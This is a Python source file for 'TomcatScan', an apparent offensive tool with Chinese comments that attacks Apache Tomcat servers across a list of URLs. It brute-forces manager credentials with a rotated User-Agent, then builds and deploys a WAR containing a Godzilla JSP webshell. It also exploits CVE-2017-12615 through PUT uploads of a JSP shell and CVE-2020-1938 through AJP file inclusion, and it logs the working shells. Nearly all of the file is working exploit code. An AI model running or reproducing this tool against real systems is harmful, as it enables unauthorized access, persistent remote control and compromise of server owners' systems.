# -*- coding: utf-8 -*-
# @Time    : 13 1月 2025 11:29 下午
# @Author  : codervibe
# @File    : TomcatScan.py
# @Project : TomcatScan

import argparse
import logging
import os
import random
import re
import string
import sys
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse

import requests
import urllib3
import yaml
from bs4 import BeautifulSoup
from colorama import Fore, Style
from requests.auth import HTTPBasicAuth

from common.common import getRandomUserAgent
from model.Tomcat import Tomcat
from pocs.cve_2024_50379 import check_cve_2024_50379

# 忽略HTTPS请求中的不安全请求警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 配置日志格式，输出INFO级别及以上的日志消息
logging.basicConfig(level=logging.INFO, format='%(message)s')
logger = logging.getLogger()

# 多线程写结果文件时使用的互斥锁
_OUTPUT_LOCK = threading.Lock()


# 加载配置文件
def load_config(config_file):
    """
    从指定的YAML配置文件中加载配置。

    参数:
        config_file (str): 配置文件路径

    返回:
        dict: 加载的配置字典
    """
    with open(config_file, 'r', encoding='utf-8') as file:
        return yaml.safe_load(file)


# 通用文件读取函数：用于加载用户名、密码或URL列表文件
def load_file(file_path):
    """
    读取指定文件内容并返回一个包含每行内容的列表。
    自动跳过空行和以 # 开头的注释行。

    参数:
        file_path (str): 文件路径

    返回:
        list: 每行的内容组成的列表
    """
    if not os.path.isfile(file_path):
        logger.error(f"文件 {file_path} 不存在")
        return []
    with open(file_path, 'r', encoding='utf-8-sig') as file:
        return [line.strip() for line in file if line.strip() and not line.strip().startswith('#')]


# 清理URL以确保路径正确
def clean_url(url):
    """
    清理URL：去除首尾空白与末尾斜杠，并移除末尾的 /manager/html 后缀。
    注意：不能使用 str.rstrip('/manager/html')，它按字符集合裁剪会误伤路径。

    参数:
        url (str): 原始URL

    返回:
        str: 清理后的URL
    """
    cleaned = (url or "").strip().rstrip('/')
    suffix = '/manager/html'
    if cleaned.endswith(suffix):
        cleaned = cleaned[:-len(suffix)].rstrip('/')
    return cleaned


# 读取 shell 载荷内容：优先读取外置文件，兼容旧的内嵌配置
def get_shell_content(config):
    """
    获取 JSP shell 载荷内容。

    参数:
        config (dict): 配置字典

    返回:
        str: shell 载荷内容
    """
    files_cfg = config.get('files', {})
    shell_file = files_cfg.get('shell_file')
    if shell_file and os.path.isfile(shell_file):
        with open(shell_file, 'r', encoding='utf-8') as f:
            return f.read()
    if shell_file:
        logger.warning(f"{Fore.YELLOW}[!] shell 文件 {shell_file} 不存在，尝试使用内嵌内容{Style.RESET_ALL}")
    return files_cfg.get('shell_file_content') or ''


# 追加写入结果文件，保证多线程下写入安全
def append_output(output_file, line):
    """
    线程安全地向结果文件追加一行内容。

    参数:
        output_file (str): 输出文件路径
        line (str): 待写入的一行内容
    """
    with _OUTPUT_LOCK:
        with open(output_file, 'a', encoding='utf-8') as f:
            f.write(line if line.endswith('\n') else line + '\n')


# 生成随机的6位数字字母组合，用于WAR包和JSP文件名
def generate_random_string(length=6):
    """
    生成指定长度的随机字符串，包含字母和数字。

    参数:
        length (int): 字符串长度，默认为6

    返回:
        str: 生成的随机字符串
    """
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))


# 生成 WAR 文件，其中包含 Godzilla Webshell
def generate_war(config):
    """
    生成包含 Webshell 的 WAR 文件，并清理临时 JSP 文件。

    参数:
        config (dict): 配置字典，包含shell内容

    返回:
        tuple: 包含WAR文件名、随机字符串和JSP文件名的元组
    """
    shell_content = get_shell_content(config) or '<%-- 默认的 shell.jsp 内容 --%>'
    random_string = generate_random_string()
    war_file_name = f"{random_string}.war"
    shell_file_name = f"{generate_random_string()}.jsp"

    try:
        # 创建临时 JSP 文件
        with open(shell_file_name, 'w', encoding='utf-8') as jsp_file:
            jsp_file.write(shell_content)

        # 生成 WAR 包
        with zipfile.ZipFile(war_file_name, 'w', zipfile.ZIP_DEFLATED) as war:
            war.write(shell_file_name, shell_file_name)

        return war_file_name, random_string, shell_file_name
    except OSError as e:
        logger.error(f"[-] WAR 包生成失败: {str(e)}")
        return None, None, None
    finally:
        # 无论成功与否都清理临时 JSP 文件
        if os.path.isfile(shell_file_name):
            try:
                os.remove(shell_file_name)
            except OSError as e:
                logger.error(f"[-] 删除临时 JSP 文件失败: {str(e)}")


# 获取登录后的JSESSIONID和CSRF_NONCE，用于进一步的WAR文件上传
def get_jsessionid_and_csrf_nonce(url, username, password):
    """
    获取登录后的JSESSIONID和CSRF_NONCE，用于进一步的WAR文件上传。

    参数:
        url (str): 目标URL
        username (str): 用户名
        password (str): 密码

    返回:
        tuple: 包含JSESSIONID、CSRF_NONCE、文件上传字段名和成功标志的元组
    """
    try:
        login_url = f"{url}/manager/html"
        response = requests.get(login_url, auth=HTTPBasicAuth(username, password), verify=False, timeout=3)
        response.raise_for_status()

        cookies = response.cookies
        jsessionid = cookies.get('JSESSIONID')
        if not jsessionid:
            return None, None, None, False

        # 使用 BeautifulSoup 解析 HTML 并提取 CSRF_NONCE 和文件上传字段名
        soup = BeautifulSoup(response.text, 'html.parser')

        # 提取 CSRF_NONCE 值
        csrf_nonce = None
        csrf_nonce_match = re.search(r'org\.apache\.catalina\.filters\.CSRF_NONCE=([A-F0-9]+)', response.text)
        if csrf_nonce_match:
            csrf_nonce = csrf_nonce_match.group(1)
        else:
            # 兼容隐藏在表单 input 中的 CSRF_NONCE
            nonce_input = soup.find('input', {'name': 'org.apache.catalina.filters.CSRF_NONCE'})
            if nonce_input and nonce_input.get('value'):
                csrf_nonce = nonce_input['value']

        # 提取文件上传字段名
        file_input = soup.find('input', {'type': 'file'})
        file_field_name = file_input['name'] if file_input else 'file'

        return jsessionid, csrf_nonce, file_field_name, True
    except requests.exceptions.RequestException as e:
        logger.warning(f"{Fore.YELLOW}[!] 网络错误 {url}: {str(e)}{Style.RESET_ALL}")
        return None, None, None, False


# 部署 Godzilla Webshell 并尝试访问上传的 Webshell
def deploy_godzilla_war(url, username, password, war_file_path, random_string, shell_file_name, output_file,
                        max_retries, retry_delay):
    """
    部署Godzilla Webshell并尝试访问上传的Webshell。

    参数:
        url (str): 目标URL
        username (str): 用户名
        password (str): 密码
        war_file_path (str): WAR文件路径
        random_string (str): 随机字符串
        shell_file_name (str): JSP文件名
        output_file (str): 输出文件路径
        max_retries (int): 最大重试次数
        retry_delay (int): 重试延迟时间（秒）

    返回:
        None
    """
    # 清理 URL，确保格式正确
    url = clean_url(url)
    # 获取 JSESSIONID 和 CSRF_NONCE，用于后续的上传操作
    jsessionid, csrf_nonce, file_field_name, success = get_jsessionid_and_csrf_nonce(url, username, password)

    # 如果未能获取 JSESSIONID、csrf_nonce，则删除 WAR 文件
    if not success:
        if os.path.isfile(war_file_path):
            try:
                os.remove(war_file_path)
            except OSError as e:
                logger.error(f"[-] 删除 WAR 文件失败: {str(e)}")
        return

    attempt = 0
    while attempt < max_retries:
        try:
            # 使用获取到的 JSESSIONID 和 CSRF_NONCE 进行上传
            csrf_query = f"?org.apache.catalina.filters.CSRF_NONCE={csrf_nonce}" if csrf_nonce else ""
            deploy_url = f"{url}/manager/html/upload{csrf_query}"
            cookies = {'JSESSIONID': jsessionid}

            # 打开 WAR 文件进行二进制读取
            with open(war_file_path, 'rb') as war_file:
                # 准备文件字典，包括文件名、文件对象和MIME类型
                files = {file_field_name: (os.path.basename(war_file_path), war_file, 'application/octet-stream')}
                # 发送POST请求上传文件
                response = requests.post(deploy_url, cookies=cookies, auth=HTTPBasicAuth(username, password),
                                         files=files, verify=False, timeout=3)
            # 检查HTTP响应状态
            response.raise_for_status()
            shell_url = f"{url}/{random_string}/{shell_file_name}"

            # 尝试获取Webshell
            shell_response = requests.get(shell_url, cookies=cookies, auth=HTTPBasicAuth(username, password),
                                          verify=False, timeout=3)
            if shell_response.status_code == 200:
                # 如果成功获取Webshell，记录相关信息
                logger.info(f"{Fore.RED}[+] 成功获取 Webshell: {shell_url}{Style.RESET_ALL}")
                append_output(output_file, f"{url} {username}:{password} - Webshell: {shell_url}")
            else:
                # 如果获取Webshell失败，发出警告
                logger.warning(f"{Fore.YELLOW}[!] 获取 Webshell 失败: {shell_url} {Style.RESET_ALL}")
            break  # 成功后退出循环
        except requests.exceptions.RequestException as e:
            logger.warning(f"{Fore.YELLOW}[!] 网站访问失败 {url}: {str(e)}{Style.RESET_ALL}")

        attempt += 1
        if attempt < max_retries:
            logger.info(f"{Fore.CYAN}[!] 重试上传 ({attempt}/{max_retries})...{Style.RESET_ALL}")
            time.sleep(retry_delay)  # 重试前等待设定时间

    # 上传成功或失败后，删除 WAR 文件
    if os.path.isfile(war_file_path):
        try:
            os.remove(war_file_path)
        except OSError as e:
            logger.error(f"[-] 删除 WAR 文件失败: {str(e)}")


# 弱口令检测函数
def check_weak_password(url, usernames, passwords, output_file, max_retries, retry_delay, config, proxies=None):
    """
    检测弱口令并记录成功登录的信息。

    参数:
        url (str): 目标URL
        usernames (list): 用户名列表
        passwords (list): 密码列表
        output_file (str): 输出文件路径
        max_retries (int): 最大重试次数
        retry_delay (int): 重试延迟时间（秒）
        config (dict): 配置字典
        proxies (dict, optional): 代理设置，格式为 {'http': 'http://10.10.1.10:3128', 'https': 'http://10.10.1.10:1080'}

    返回:
        tuple: 包含成功登录的URL、用户名和密码的元组
    """
    # 移除URL末尾的斜杠，确保URL格式一致性
    base_url = clean_url(url)
    # 检查URL是否包含特定路径，如果没有则添加
    if not base_url.endswith('/manager/html'):
        url_with_path = f"{base_url}/manager/html"
    else:
        url_with_path = base_url

    # 随机选择一个User-Agent，以避免因请求模式一致而被服务器识别为自动化请求
    headers = {
        "User-Agent": getRandomUserAgent()
    }

    # 初始化尝试次数
    attempt = 0
    # 开始重试循环，直到达到最大重试次数
    while attempt < max_retries:
        try:
            # 遍历用户名列表
            for username in usernames:
                # 遍历密码列表
                for password in passwords:
                    # 发起GET请求，包含基本认证信息和代理设置
                    response = requests.get(url=url_with_path, auth=HTTPBasicAuth(username, password), headers=headers,
                                            timeout=10, verify=False, proxies=proxies)
                    # 如果登录成功
                    if response.status_code == 200:
                        # 记录成功登录的信息
                        success_entry = f"{url_with_path} {username}:{password}"
                        logger.info(f"{Fore.RED}[+] 登录成功 {success_entry}{Style.RESET_ALL}")
                        # 将成功登录的信息写入输出文件
                        append_output(output_file, success_entry)

                        # 登录成功后生成WAR文件
                        war_file_name, random_string, shell_file_name = generate_war(config)
                        if war_file_name:
                            # 部署 Godzilla WAR 包并尝试获取 shell
                            deploy_godzilla_war(url_with_path, username, password, war_file_name, random_string,
                                                shell_file_name,
                                                output_file,
                                                config['retry']['deploy_godzilla_war']['max_retries'],
                                                config['retry']['deploy_godzilla_war']['retry_delay'])
                        # 返回成功登录的URL、用户名和密码
                        return url_with_path, username, password
                    else:
                        # 记录登录失败的信息
                        logger.info(
                            f"{Fore.GREEN}[-] 失败: {username}:{password} {Fore.WHITE}({response.status_code}) {Fore.BLUE}{url_with_path}{Style.RESET_ALL}")
            # 如果检查完所有用户密码对则退出循环
            break
        except requests.exceptions.RequestException as e:
            # 记录网站无法访问的警告信息
            logger.warning(
                f"{Fore.YELLOW}[!] 网站无法访问 {url_with_path} 尝试重新访问 {attempt + 1}/{max_retries}{Style.RESET_ALL} {Fore.WHITE}({e})")
            # 重试前等待
            time.sleep(retry_delay)
            # 增加重试次数
            attempt += 1
    # 如果达到最大重试次数，记录错误信息并返回None
    if attempt >= max_retries:
        logger.error(
            f"{Fore.CYAN}[*] 最大重试次数已达，无法访问 {url_with_path}，将该 URL 从检测列表中移除 {Style.RESET_ALL}")
        return None  # 返回 None 表示该 URL 无法访问

    # 如果没有成功登录，返回URL和None值
    return url, None, None


# 动态调整线程池大小，确保资源使用合理
def adjust_thread_pool_size(combination_count, max_workers_limit, min_workers, combination_per_thread):
    """
    根据用户名和密码组合总数动态调整线程池大小。

    参数:
        combination_count (int): 用户名和密码组合总数
        max_workers_limit (int): 线程池最大限制
        min_workers (int): 线程池最小值
        combination_per_thread (int): 每个线程处理的组合数

    返回:
        int: 调整后的线程池大小
    """
    # 如果没有组合或者负数个组合，返回最小线程数
    if combination_count <= 0:
        return min_workers
    # 根据用户配置的每多少个组合分配一个线程，并确保至少有min_workers个线程
    calculated_workers = max((combination_count + combination_per_thread - 1) // combination_per_thread, min_workers)

    # 保证线程数不超过max_workers_limit
    workers = min(calculated_workers, max_workers_limit)
    # 记录日志，说明根据组合数调整线程池大小
    logger.info(f"根据用户名和密码组合总数 {combination_count} 调整线程池大小为 {workers}")
    return workers


def validate_config(config):
    """
    验证配置文件是否包含必要的字段。

    参数:
        config (dict): 配置字典

    返回:
        bool: 配置是否有效
    """
    if not isinstance(config, dict):
        logger.error("配置文件内容为空或格式错误")
        return False

    required_fields = {
        'files': ['url_file', 'user_file', 'passwd_file', 'output_file'],
        'retry': ['check_weak_password', 'deploy_godzilla_war'],
        'thread_pool': ['max_workers_limit', 'min_workers', 'combination_per_thread']
    }

    for section, fields in required_fields.items():
        if section not in config or not isinstance(config[section], dict):
            logger.error(f"配置文件中缺少 {section} 部分")
            return False
        for field in fields:
            if field not in config[section]:
                logger.error(f"配置文件中 {section} 部分缺少 {field} 字段")
                return False

    # shell 载荷必须至少通过 shell_file 或 shell_file_content 之一提供
    files_cfg = config['files']
    if 'shell_file' not in files_cfg and 'shell_file_content' not in files_cfg:
        logger.error("配置文件中 files 部分缺少 shell_file 或 shell_file_content 字段")
        return False

    return True


# CVE-2017-12615与CNVD_2020_10487漏洞检测函数
def check_cve_2017_12615_and_cnvd_2020_10487(url, config):
    """
    检测给定URL是否存在CVE-2017-12615或CNVD_2020_10487漏洞。

    参数:
    - url: 目标URL。
    - config: 配置信息字典。

    返回:
    - success: 漏洞利用是否成功。
    - vuln_type: 漏洞类型。
    - exploit_url: 漏洞利用的URL。
    """
    try:
        # 生成随机JSP文件名和shell内容
        jsp_file_name = f"{generate_random_string()}.jsp"
        shell_file_content = get_shell_content(config) or '<%-- 默认的 shell 内容 --%>'

        headers = {
            "User-Agent": getRandomUserAgent(),
            "Connection": "close",
            "Content-Type": "application/octet-stream"
        }

        # 清理 URL 确保正确格式
        url = clean_url(url)

        # 1. 检测CVE-2017-12615漏洞 (PUT方法上传JSP)
        exploit_methods = [
            f"{url}/{jsp_file_name}/",  # 利用方式 1: PUT /222.jsp/
            f"{url}/{jsp_file_name}%20",  # 利用方式 2: PUT /222.jsp%20
            f"{url}/{jsp_file_name}::$DATA"  # 利用方式 3: PUT /222.jsp::$DATA
        ]

        for idx, method_url in enumerate(exploit_methods):
            response = requests.put(method_url, data=shell_file_content, headers=headers, verify=False, timeout=3)
            if response.status_code in [201, 204]:
                check_url = f"{url}/{jsp_file_name}"
                check_response = requests.get(check_url, verify=False, timeout=3)

                if check_response.status_code == 200:
                    logger.info(
                        f"{Fore.RED}[+] CVE-2017-12615 远程代码执行成功: {check_url} {Style.RESET_ALL} (利用方式: {method_url})")
                    return True, "CVE-2017-12615", check_url  # 返回漏洞类型和URL
                else:
                    logger.warning(
                        f"{Fore.RED}[!] CVE-2017-12615 文件上传成功，但访问失败: {check_url} {Style.RESET_ALL}")
            else:
                logger.warning(
                    f"{Fore.GREEN}[-] 失败: CVE-2017-12615 漏洞利用方式{idx + 1} {Fore.WHITE}({response.status_code}) {Fore.BLUE}{method_url} {Style.RESET_ALL}")

        # 2. 检测漏洞 (AJP协议漏洞本地文件包含)
        tomcat_conn = None
        try:
            # 解析 URL 并提取主机名
            parsed_url = urlparse(url)
            # 自动去掉端口号
            target_host = parsed_url.hostname
            # 从配置文件中读取 Tomcat 的 AJP 端口、文件路径和判断条件
            target_port = config['cnvd_2020_10487']['port']
            file_path = config['cnvd_2020_10487']['file_path']
            lfi_check = config['cnvd_2020_10487']['lfi_check']

            # 初始化Tomcat AJP连接（带超时）
            tomcat_conn = Tomcat.Tomcat(target_host, target_port, timeout=5)

            # 发送请求，尝试进行LFI (本地文件包含)
            _, data = tomcat_conn.perform_request('/asdf', attributes=[
                {'name': 'req_attribute', 'value': ['javax.servlet.include.request_uri', '/']},
                {'name': 'req_attribute', 'value': ['javax.servlet.include.path_info', file_path]},
                {'name': 'req_attribute', 'value': ['javax.servlet.include.servlet_path', '/']}
            ])

            if data:
                # 将接收到的数据解码为字符串，容错处理非 UTF-8 字节
                result_data = "".join([d.data.decode('utf-8', errors='replace') for d in data])
                # 检查返回的数据中是否包含指定的判断条件
                if lfi_check in result_data:
                    # 如果包含，说明成功进行了本地文件包含
                    logger.info(
                        f"{Fore.RED}[+] CVE-2020-1938/CNVD-2020-10487 本地文件包含成功: {target_host}:{target_port} {Style.RESET_ALL}")
                    # 返回漏洞类型和URL
                    return True, "CVE-2020-1938/CNVD-2020-10487", f"ajp://{target_host}:{target_port}/{file_path}"
        except Exception as e:
            # 如果发生异常，记录失败信息
            logger.warning(
                f"{Fore.GREEN}[-] 失败: CVE-2020-1938/CNVD-2020-10487 {Fore.BLUE}{url} {Fore.YELLOW}{str(e)} {Style.RESET_ALL}")
        finally:
            if tomcat_conn is not None:
                tomcat_conn.close()

        return False, None, None  # 如果两个漏洞都未被利用成功，返回默认的失败值

    except requests.exceptions.RequestException as e:
        logger.warning(f"{Fore.YELLOW}{str(e)} ")
        return False, None, None


# 在每个URL上执行CVE-2017-12615、CNVD_2020_10487检测并继续进行弱口令检测
def detect_and_check(url, usernames, passwords, output_file, config, proxies):
    """
    对给定URL进行漏洞检测，并记录结果。

    参数:
    - url: 目标URL。
    - usernames: 用户名列表。
    - passwords: 密码列表。
    - output_file: 结果输出文件名。
    - config: 配置信息字典。
    - proxies: 代理设置，格式为 {'http': 'http://10.10.1.10:3128', 'https': 'http://10.10.1.10:1080'}
    """

    # 检测特定CVE和CNVD漏洞
    # 如果漏洞利用成功，则将结果追加到输出文件
    success, vuln_type, exploit_url = check_cve_2017_12615_and_cnvd_2020_10487(url, config)
    if success:
        target_host = url.split("://")[-1].split("/")[0]
        append_output(output_file, f"{target_host} - {vuln_type} Exploited: {exploit_url}")

    # 检测 CVE-2024-50379 条件竞争漏洞
    success, vuln_type, exploit_url = check_cve_2024_50379(url, config)
    if success:
        target_host = url.split("://")[-1].split("/")[0]
        append_output(output_file, f"{target_host} - {vuln_type} Exploited: {exploit_url}")

    # 无论漏洞利用成功与否，都进行弱口令检测
    logger.info(f"{Fore.GREEN}[+] 接下来进行弱口令检测.........")
    check_weak_password(url, usernames, passwords, output_file,
                        config['retry']['check_weak_password']['max_retries'],
                        config['retry']['check_weak_password']['retry_delay'],
                        config,
                        proxies)


def parse_args(argv=None):
    """
    解析命令行参数。

    参数:
        argv (list, optional): 参数列表

    返回:
        argparse.Namespace: 解析结果
    """
    parser = argparse.ArgumentParser(description="Tomcat 漏洞检测工具")
    parser.add_argument("-c", "--config", default="config.yaml", help="配置文件路径，默认 config.yaml")
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--proxy", action="store_true", help="使用配置文件中的代理")
    group.add_argument("--no-proxy", action="store_true", help="禁用代理")
    return parser.parse_args(argv)


def resolve_proxy(args, config):
    """
    决定是否使用代理：优先使用命令行参数，无参数时在交互终端中询问。

    参数:
        args (argparse.Namespace): 命令行参数
        config (dict): 配置字典

    返回:
        tuple: (proxies 配置或 None, 是否继续执行)
    """
    use_proxy = None
    if args.proxy:
        use_proxy = True
    elif args.no_proxy:
        use_proxy = False
    elif sys.stdin.isatty():
        while use_proxy is None:
            use_proxy_input = input("是否使用代理？(Y/N): ").strip().upper()
            if use_proxy_input in ['Y', 'N']:
                use_proxy = use_proxy_input == 'Y'
            else:
                logger.warning(f"{Fore.RED}输入无效，请输入 Y 或 N。")
    else:
        # 非交互环境默认不使用代理，避免阻塞
        use_proxy = False

    if not use_proxy:
        logger.info(f"{Fore.RED}[-] 不使用代理")
        return None, True

    proxies = config.get('proxies') or {}
    if not proxies:
        logger.error("配置文件中未配置 proxies 代理设置。")
        return None, False
    logger.info(f"{Fore.GREEN}[+] 使用代理: {proxies}")
    return proxies, True


# 主函数
def main(argv=None):
    """
    主函数，负责加载配置、初始化资源并启动漏洞检测流程。
    """
    args = parse_args(argv)

    # 加载配置文件
    try:
        config = load_config(args.config)
    except (OSError, yaml.YAMLError) as e:
        logger.error(f"加载配置文件失败 {args.config}: {e}")
        return

    # 验证配置文件
    if not validate_config(config):
        return

    # 决定代理配置
    proxies, should_continue = resolve_proxy(args, config)
    if not should_continue:
        return

    # 加载 URL、用户名和密码文件
    urls = load_file(config['files']['url_file'])
    usernames = load_file(config['files']['user_file'])
    passwords = load_file(config['files']['passwd_file'])
    output_file = config['files']['output_file']

    if not urls:
        logger.error("URL 列表为空，停止检测。")
        return
    if not usernames or not passwords:
        logger.warning(f"{Fore.YELLOW}[!] 用户名或密码字典为空，将跳过弱口令检测{Style.RESET_ALL}")

    # 获取线程池配置
    max_workers_limit = config['thread_pool']['max_workers_limit']
    min_workers = config['thread_pool']['min_workers']
    combination_per_thread = config['thread_pool'].get('combination_per_thread', 200)  # 默认200

    # 计算用户名和密码组合总数
    combination_count = len(urls) * len(usernames) * len(passwords)

    # 根据组合总数调整线程池大小
    workers = adjust_thread_pool_size(combination_count, max_workers_limit, min_workers, combination_per_thread)
    # 实际并发不需要超过 URL 数量
    workers = max(1, min(workers, len(urls)))

    # 使用线程池执行检测任务
    with ThreadPoolExecutor(max_workers=workers) as executor:
        futures = [
            executor.submit(detect_and_check, url, usernames, passwords, output_file, config, proxies) for url in urls
        ]

        # 等待所有任务完成
        for future in as_completed(futures):
            future.result()


if __name__ == "__main__":
    main()
